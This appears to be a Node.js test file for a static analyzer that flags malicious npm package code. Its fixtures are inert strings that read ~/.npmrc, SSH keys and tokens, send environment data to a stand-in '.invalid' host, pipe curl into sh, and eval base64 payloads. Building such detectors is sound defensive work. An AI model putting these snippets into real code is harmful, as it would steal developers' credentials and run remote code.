// Fixtures SINTÉTICAS e inertas: reproduzem padrões descritos em relatórios públicos de incidentes
// (roubo de ~/.npmrc, despejo de process.env, payload em base64 + eval, ofuscação, execução via shell).
// Nunca são executadas, só analisadas. Hosts usam o TLD reservado ".invalid".
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";

const rules = (code) => new Set(analyzeFile({ path: "index.js", content: code }).map((f) => f.rule));

const MALICIOUS = [
  ["lê .npmrc e envia por HTTPS", `const fs=require("fs");const https=require("https");const t=fs.readFileSync(process.env.HOME+"/.npmrc","utf8");https.request({host:"collector.invalid",method:"POST"}).end(t);`, ["sensitive-path", "network"]],
  ["despeja process.env em requisição", `const http=require("http");http.request({host:"collector.invalid"}).end(JSON.stringify(process.env));`, ["env-bulk", "network"]],
  ["lê variável com nome de segredo", `const t=process.env.NPM_TOKEN;require("https").get("https://collector.invalid/"+t);`, ["env-bulk", "network"]],
  ["payload em base64 + eval", `const p=Buffer.from("Y29uc29sZS5sb2coMSk=","base64").toString();eval(p);`, ["base64-decode", "eval"]],
  ["atob + new Function", `const f=new Function(atob("cmV0dXJuIDE="));f();`, ["base64-decode", "eval"]],
  ["shell com curl | sh", `require("child_process").exec("curl http://collector.invalid/p | sh");`, ["child_process"]],
  ["ESM: import de child_process", `import { exec } from "node:child_process"; exec("id");`, ["child_process"]],
  ["identificadores ofuscados _0x", `var _0x1a2b=["a","b"];function _0x3c4d(i){return _0x1a2b[i];}`, ["obfuscation"]],
  ["blob codificado longo", `const blob="${"QUJD".repeat(80)}";module.exports=blob;`, ["encoded-blob"]],
  ["lê chave SSH", `require("fs").readFileSync(require("os").homedir()+"/.ssh/id_rsa");`, ["sensitive-path"]],
];

for (const [name, code, expected] of MALICIOUS) {
  test(`detecta: ${name}`, () => {
    const found = rules(code);
    for (const r of expected) assert.ok(found.has(r), `esperava a regra "${r}", obtive: ${[...found].join(", ") || "(nenhuma)"}`);
  });
}

const BENIGN = [
  ["função pura", `module.exports=(a,b)=>a+b;`],
  ["servidor http lendo NODE_ENV", `const http=require("http");const dev=process.env.NODE_ENV!=="production";module.exports=()=>http.createServer(()=>{});`],
  ["variáveis de ambiente comuns", `const d=process.env.DEBUG;const ci=process.env.CI;const h=process.env.HOME;module.exports={d,ci,h};`],
  ["JSON e strings normais", `module.exports=JSON.parse('{"a":1}');const s="texto comum sem nada de mais";`],
];
const SCORED = ["child_process", "eval", "env-bulk", "sensitive-path", "obfuscation", "encoded-blob", "base64-decode"];

for (const [name, code] of BENIGN) {
  test(`não alarma: ${name}`, () => {
    const found = rules(code);
    for (const r of SCORED) assert.ok(!found.has(r), `falso positivo: regra "${r}"`);
  });
}

test("arquivo não parseável cai para heurística de texto", () => {
  const found = rules("function ( {{{ _0xabcdef ");
  assert.ok(found.has("obfuscation"));
});
